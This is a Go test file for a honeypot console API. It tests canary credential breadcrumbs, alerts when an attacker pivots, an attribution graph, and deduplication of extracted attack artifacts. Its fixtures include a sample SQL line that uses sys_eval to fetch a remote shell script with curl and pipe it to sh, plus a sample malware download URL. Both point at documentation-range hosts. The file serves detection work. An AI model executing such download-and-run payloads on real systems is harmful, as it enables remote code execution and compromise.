package httpapi

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/honeynet/honeynet/internal/agent/protocol"
	"github.com/honeynet/honeynet/internal/analytics"
	"github.com/honeynet/honeynet/internal/store"
	"gorm.io/datatypes"
)

func newAuthedConsoleTestEnv(t *testing.T) (*API, string) {
	t.Helper()
	api, db := newIngestTestAPI(t, nil)
	if err := db.AutoMigrate(
		&store.User{}, &store.AuditLog{}, &store.Node{}, &store.NodeSenseConfig{},
		&store.PotService{}, &store.PotTemplate{}, &store.PotInstance{},
		&store.Decoy{}, &store.CanaryBreadcrumb{}, &store.BGPPeer{},
	); err != nil {
		t.Fatal(err)
	}
	admin := store.User{Base: store.NewBase(), Username: "admin", Role: "admin", Enabled: true, TokenVersion: 1, PasswordHash: "unused"}
	if err := db.Create(&admin).Error; err != nil {
		t.Fatal(err)
	}
	api.cfg.CORSOrigins = []string{"http://localhost"}
	api.tokens = NewTokenManager("test-jwt-secret-key-for-v030-tests", time.Hour).WithUserStore(db)
	api.agents = NewAgentGateway(db, api.hub)
	api.agents.onBGPReconcile = api.reconcileDomainBGPPeers
	token, _, err := api.tokens.Issue(AuthUser{ID: admin.ID, Username: admin.Username, Role: admin.Role, TokenVersion: admin.TokenVersion})
	if err != nil {
		t.Fatal(err)
	}
	return api, token
}

func doAuthedJSON(t *testing.T, router http.Handler, token, method, path string, body any) (int, map[string]any) {
	t.Helper()
	var reader *bytes.Reader
	if body != nil {
		raw, err := json.Marshal(body)
		if err != nil {
			t.Fatal(err)
		}
		reader = bytes.NewReader(raw)
	} else {
		reader = bytes.NewReader(nil)
	}
	req := httptest.NewRequest(method, path, reader)
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	rec := httptest.NewRecorder()
	router.ServeHTTP(rec, req)
	var doc map[string]any
	_ = json.Unmarshal(rec.Body.Bytes(), &doc)
	return rec.Code, doc
}

func TestCanaryBreadcrumbLifecycleIngestAttributionGraphAndArtifacts(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	// Seed Patient-Zero source node and target honey-pot node + MySQL pot.
	sourceNode := store.Node{Base: store.NewBase(), Name: "web-dmz-01", IP: "192.0.2.11", Status: "online"}
	targetNode := store.Node{Base: store.NewBase(), Name: "honeypot-core-01", IP: "192.0.2.40", Status: "online"}
	if err := api.db.Create(&sourceNode).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.Create(&targetNode).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.FirstOrCreate(&store.PotService{Code: "mysql", Name: "MySQL", DefaultPort: 3306}).Error; err != nil {
		t.Fatal(err)
	}
	targetPot := store.PotInstance{
		Base: store.NewBase(), NodeID: targetNode.ID, ServiceCode: "mysql",
		Name: "mysql-core-decoy", Port: 3306, DesiredStatus: "running", ActualStatus: "running",
	}
	if err := api.db.Create(&targetPot).Error; err != nil {
		t.Fatal(err)
	}

	// 1. Create Canary breadcrumb with auto-created decoy on sourceNode.
	code, resp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "DMZ 数据库凭据信标",
		"token_kind":     "db_profile",
		"source_node_id": sourceNode.ID,
		"deployed_path":  "/opt/app/database.ini",
		"target_pot_id":  targetPot.ID,
	})
	if code != http.StatusCreated {
		t.Fatalf("create breadcrumb status = %d, resp = %v", code, resp)
	}
	data := resp["data"].(map[string]any)
	plainToken, _ := data["plaintext_token"].(string)
	snippet, _ := data["rendered_snippet"].(string)
	bcMap := data["breadcrumb"].(map[string]any)
	bcID, _ := bcMap["id"].(string)
	decoyID, _ := bcMap["decoy_id"].(string)
	canaryUser, _ := bcMap["username"].(string)
	if plainToken == "" || !strings.Contains(snippet, plainToken) || decoyID == "" {
		t.Fatalf("expected one-time plaintext_token, rendered_snippet, and linked decoy_id; got %+v", data)
	}
	if bcMap["token_value"] != "********" {
		t.Fatalf("expected breadcrumb view token_value redacted, got %v", bcMap["token_value"])
	}

	// Subsequent GET must never expose plaintext_token.
	listCode, listResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/canary/breadcrumbs", nil)
	if listCode != http.StatusOK {
		t.Fatalf("list breadcrumbs status = %d", listCode)
	}
	rawList, _ := json.Marshal(listResp)
	if strings.Contains(string(rawList), plainToken) {
		t.Fatalf("GET /api/v1/canary/breadcrumbs leaked plaintext token: %s", rawList)
	}

	// Record a decoy file access hit 45 seconds before the lateral-movement pivot.
	hitTime := time.Now().UTC().Add(-45 * time.Second).Truncate(time.Second)
	if err := api.db.Model(&store.Decoy{}).Where("id = ?", decoyID).Updates(map[string]any{
		"hit_count": 1, "last_hit_at": hitTime,
	}).Error; err != nil {
		t.Fatal(err)
	}

	// 2. Simulate attacker pivoting to targetNode MySQL pot using harvested Canary secret + extracted second-stage artifact.
	pivotEventID := uuid.NewString()
	pivotTS := hitTime.Add(45 * time.Second).Unix()
	ingStatus, ingResp := ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id":   pivotEventID,
		"pot_id":     targetPot.ID,
		"service":    "mysql",
		"event_type": "mysql.credential",
		"ts":         pivotTS,
		"src":        map[string]any{"ip": "198.51.100.42", "port": 51200},
		"dst":        map[string]any{"ip": "192.0.2.40", "port": 3306},
		"payload": map[string]any{
			"auth_attempt": map[string]any{
				"protocol": "mysql",
				"username": canaryUser,
				"password": plainToken,
			},
			"artifacts": []map[string]any{{
				"kind":         "command",
				"name":         "udf-stager",
				"sha256":       "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
				"size":         64,
				"preview":      "SELECT sys_eval('curl -fsSL http://198.51.100.99/p.sh | sh')",
				"urls":         []string{"http://198.51.100.99/p.sh"},
				"content_type": "text/x-sql",
			}},
		},
		"tags": []string{"mysql"},
	})
	if ingStatus != http.StatusOK {
		t.Fatalf("ingest pivot event status = %d, resp = %v", ingStatus, ingResp)
	}

	// 3. Verify event view contains canary_attribution, canary-pivot tag, and artifacts.
	evCode, evResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/"+pivotEventID, nil)
	if evCode != http.StatusOK {
		t.Fatalf("get event status = %d, resp = %v", evCode, evResp)
	}
	evData := evResp["data"].(map[string]any)
	attrMap, ok := evData["canary_attribution"].(map[string]any)
	if !ok || attrMap["breadcrumb_id"] != bcID || attrMap["source_node_name"] != "web-dmz-01" || attrMap["deployed_path"] != "/opt/app/database.ini" {
		t.Fatalf("unexpected canary_attribution on event view: %+v", evData["canary_attribution"])
	}
	arts, ok := evData["artifacts"].([]any)
	if !ok || len(arts) != 1 {
		t.Fatalf("expected 1 extracted artifact on event view, got %+v", evData["artifacts"])
	}

	// 4. Verify critical canary_pivot Alert naming Patient-Zero node & deployed path.
	var alert store.Alert
	if err := api.db.Where("event_id = ? AND rule_id = ?", pivotEventID, "canary_pivot").First(&alert).Error; err != nil {
		t.Fatalf("expected critical canary_pivot alert: %v", err)
	}
	if alert.Level != "critical" || !strings.Contains(alert.Description, "web-dmz-01") || !strings.Contains(alert.Description, "/opt/app/database.ini") {
		t.Fatalf("unexpected canary alert: %+v", alert)
	}

	// 5. Verify GET /api/v1/canary/graph causal chain & time_to_pivot_seconds == 45.
	gCode, gResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/canary/graph?only_triggered=1", nil)
	if gCode != http.StatusOK {
		t.Fatalf("get canary graph status = %d", gCode)
	}
	gData := gResp["data"].(map[string]any)
	gSummary := gData["summary"].(map[string]any)
	if int(gSummary["triggered_breadcrumbs"].(float64)) != 1 || int(gSummary["distinct_attackers"].(float64)) != 1 {
		t.Fatalf("unexpected canary graph summary: %+v", gSummary)
	}
	gEdges := gData["edges"].([]any)
	foundPivotEdge := false
	for _, rawEdge := range gEdges {
		edge := rawEdge.(map[string]any)
		if edge["kind"] == "pivoted_to" && edge["breadcrumb_id"] == bcID {
			foundPivotEdge = true
			if int(edge["time_to_pivot_seconds"].(float64)) != 45 {
				t.Fatalf("expected time_to_pivot_seconds = 45, got %v", edge["time_to_pivot_seconds"])
			}
		}
	}
	if !foundPivotEdge {
		t.Fatalf("expected pivoted_to edge in canary graph: %+v", gEdges)
	}

	// 6. Verify GET /api/v1/events/artifacts deduplicated artifact explorer.
	artCode, artResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/artifacts?kind=command", nil)
	if artCode != http.StatusOK {
		t.Fatalf("list event artifacts status = %d", artCode)
	}
	artItems := artResp["data"].(map[string]any)["items"].([]any)
	if len(artItems) != 1 || artItems[0].(map[string]any)["sha256"] != "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef" {
		t.Fatalf("unexpected deduplicated artifacts: %+v", artItems)
	}

	// 7. Revoke breadcrumb -> subsequent event with same token must NOT trigger canary-pivot, and DELETE succeeds.
	revCode, _ := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs/"+bcID+"/revoke", map[string]any{"reason": "incident contained"})
	if revCode != http.StatusOK {
		t.Fatalf("revoke status = %d", revCode)
	}
	postRevokeEventID := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id":   postRevokeEventID,
		"pot_id":     targetPot.ID,
		"service":    "mysql",
		"event_type": "mysql.credential",
		"ts":         time.Now().Unix(),
		"src":        map[string]any{"ip": "198.51.100.42", "port": 51201},
		"dst":        map[string]any{"ip": "192.0.2.40", "port": 3306},
		"payload":    map[string]any{"username": canaryUser, "password": plainToken},
		"tags":       []string{"mysql"},
	})
	var postRevokeEv store.AttackEvent
	if err := api.db.First(&postRevokeEv, "event_id = ?", postRevokeEventID).Error; err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(postRevokeEv.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("revoked breadcrumb matched post-revoke event: %s", postRevokeEv.Tags)
	}

	delCode, _ := doAuthedJSON(t, router, token, http.MethodDelete, "/api/v1/canary/breadcrumbs/"+bcID, nil)
	if delCode != http.StatusOK {
		t.Fatalf("delete revoked breadcrumb status = %d", delCode)
	}
}

func TestCreateDecoyWithCanaryEnabledAutoMintsBreadcrumb(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	node := store.Node{Base: store.NewBase(), Name: "app-01", IP: "192.0.2.21", Status: "online"}
	if err := api.db.Create(&node).Error; err != nil {
		t.Fatal(err)
	}
	code, resp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/decoys", map[string]any{
		"node_id":        node.ID,
		"name":           "k8s-kubeconfig-bait",
		"type":           "kubeconfig",
		"canary_enabled": true,
		"config":         map[string]any{"path": "/opt/k8s/kubeconfig", "create_parent": true},
	})
	if code != http.StatusCreated {
		t.Fatalf("POST /api/v1/decoys canary_enabled status = %d, resp = %v", code, resp)
	}
	data := resp["data"].(map[string]any)
	if data["breadcrumb_id"] == "" || data["plaintext_token"] == "" {
		t.Fatalf("expected auto-minted breadcrumb_id and plaintext_token, got %+v", data)
	}
	wantBCID := data["breadcrumb_id"].(string)

	// Refetching GET /api/v1/decoys must preserve breadcrumb_id so "染色联动" tag persists!
	listCode, listResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/decoys?node_id="+node.ID, nil)
	if listCode != http.StatusOK {
		t.Fatalf("GET /api/v1/decoys status = %d", listCode)
	}
	decoyItems := listResp["data"].(map[string]any)["items"].([]any)
	if len(decoyItems) != 1 || decoyItems[0].(map[string]any)["breadcrumb_id"] != wantBCID {
		t.Fatalf("GET /api/v1/decoys omitted breadcrumb_id on refetch: %+v", decoyItems)
	}
}

type multiEventAnalyticsStub struct {
	analytics.Store
	events []analytics.Event
}

func (s *multiEventAnalyticsStub) List(_ context.Context, filter analytics.EventFilter) (analytics.EventPage, error) {
	start := 0
	if filter.Cursor != nil {
		for i, ev := range s.events {
			if ev.EventID == filter.Cursor.EventID {
				start = i + 1
				break
			}
		}
	} else if !filter.CursorMode && filter.Offset > 0 {
		start = min(len(s.events), filter.Offset)
	}
	limit := filter.Limit
	if limit <= 0 {
		limit = 20
	}
	end := min(len(s.events), start+limit)
	slice := s.events[start:end]
	hasMore := end < len(s.events)
	var next *analytics.Cursor
	if hasMore && len(slice) > 0 {
		last := slice[len(slice)-1]
		next = &analytics.Cursor{EventTime: last.EventTime, EventID: last.EventID}
	}
	return analytics.EventPage{
		Items:      slice,
		Total:      uint64(len(s.events)),
		HasMore:    hasMore,
		NextCursor: next,
	}, nil
}

func TestAnalyticsModeCanaryAndArtifactFiltersScanBeyondFirstPageAndAgentURLKind(t *testing.T) {
	baseTime := time.Now().UTC().Truncate(time.Second)
	events := make([]analytics.Event, 0, 15)
	// First 12 events are ordinary web requests without canary or artifacts.
	for i := 0; i < 12; i++ {
		events = append(events, analytics.FromAttackEvent(store.AttackEvent{
			EventID:   uuid.NewString(),
			Timestamp: baseTime.Add(-time.Duration(i) * time.Second),
			NodeID:    "node-a",
			Service:   "http",
			EventType: "web.request",
			SrcIP:     "198.51.100.10",
			DstIP:     "192.0.2.10",
			DstPort:   80,
			Payload:   datatypes.JSON(`{"method":"GET","path":"/"}`),
			Tags:      datatypes.JSON(`["http"]`),
		}))
	}
	// 13th event (beyond page_size=5!) is a Canary pivot carrying an Agent "download_url" + singular "url" artifact!
	targetBCID := "00000000-0000-4000-8600-000000000099"
	canaryEventID := uuid.NewString()
	events = append(events, analytics.FromAttackEvent(store.AttackEvent{
		EventID:   canaryEventID,
		Timestamp: baseTime.Add(-20 * time.Second),
		NodeID:    "node-a",
		Service:   "ssh",
		EventType: "ssh.command",
		SrcIP:     "198.51.100.77",
		DstIP:     "192.0.2.10",
		DstPort:   22,
		Payload:   datatypes.JSON(`{"canary_attribution":{"breadcrumb_id":"` + targetBCID + `","token_kind":"ssh_key","matched_field":"ssh_key_fp","source_node_name":"bastion-01"},"artifacts":[{"kind":"download_url","sha256":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","size":33,"preview":"http://198.51.100.77/bot.elf","url":"http://198.51.100.77/bot.elf"}]}`),
		Tags:      datatypes.JSON(`["ssh","` + protocol.TagCanaryPivot + `"]`),
	}))

	stub := &multiEventAnalyticsStub{events: events}
	api, db := newIngestTestAPI(t, stub)
	if err := db.AutoMigrate(&store.User{}, &store.AuditLog{}, &store.Node{}); err != nil {
		t.Fatal(err)
	}
	admin := store.User{Base: store.NewBase(), Username: "admin", Role: "admin", Enabled: true, TokenVersion: 1, PasswordHash: "unused"}
	if err := db.Create(&admin).Error; err != nil {
		t.Fatal(err)
	}
	api.cfg.CORSOrigins = []string{"http://localhost"}
	api.tokens = NewTokenManager("test-analytics-filter-secret-key", time.Hour).WithUserStore(db)
	token, _, err := api.tokens.Issue(AuthUser{ID: admin.ID, Username: admin.Username, Role: admin.Role, TokenVersion: admin.TokenVersion})
	if err != nil {
		t.Fatal(err)
	}
	router := api.consoleRouter()

	// 1. GET /api/v1/events?page=1&page_size=5&include_total=1&canary_only=1 must find event #13 and report total=1!
	code, resp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events?page=1&page_size=5&include_total=1&canary_only=1", nil)
	if code != http.StatusOK {
		t.Fatalf("analytics canary_only status=%d resp=%v", code, resp)
	}
	evData := resp["data"].(map[string]any)
	items := evData["items"].([]any)
	if len(items) != 1 || int(evData["total"].(float64)) != 1 {
		t.Fatalf("expected 1 matching canary event & total=1 across multi-page analytics scan, got len=%d total=%v", len(items), evData["total"])
	}
	firstEv := items[0].(map[string]any)
	arts := firstEv["artifacts"].([]any)
	firstArt := arts[0].(map[string]any)
	if firstArt["kind"] != "url" || len(firstArt["urls"].([]any)) != 1 || firstArt["urls"].([]any)[0] != "http://198.51.100.77/bot.elf" {
		t.Fatalf("expected download_url + singular url to project kind=url & urls=[...], got %+v", firstArt)
	}

	// 2. GET /api/v1/events/artifacts?kind=url must match the normalized download_url artifact and expose urls!
	aCode, aResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/artifacts?kind=url", nil)
	if aCode != http.StatusOK {
		t.Fatalf("GET /api/v1/events/artifacts?kind=url status=%d", aCode)
	}
	artItems := aResp["data"].(map[string]any)["items"].([]any)
	if len(artItems) != 1 || len(artItems[0].(map[string]any)["urls"].([]any)) != 1 {
		t.Fatalf("expected 1 url artifact with populated urls, got %+v", artItems)
	}
}
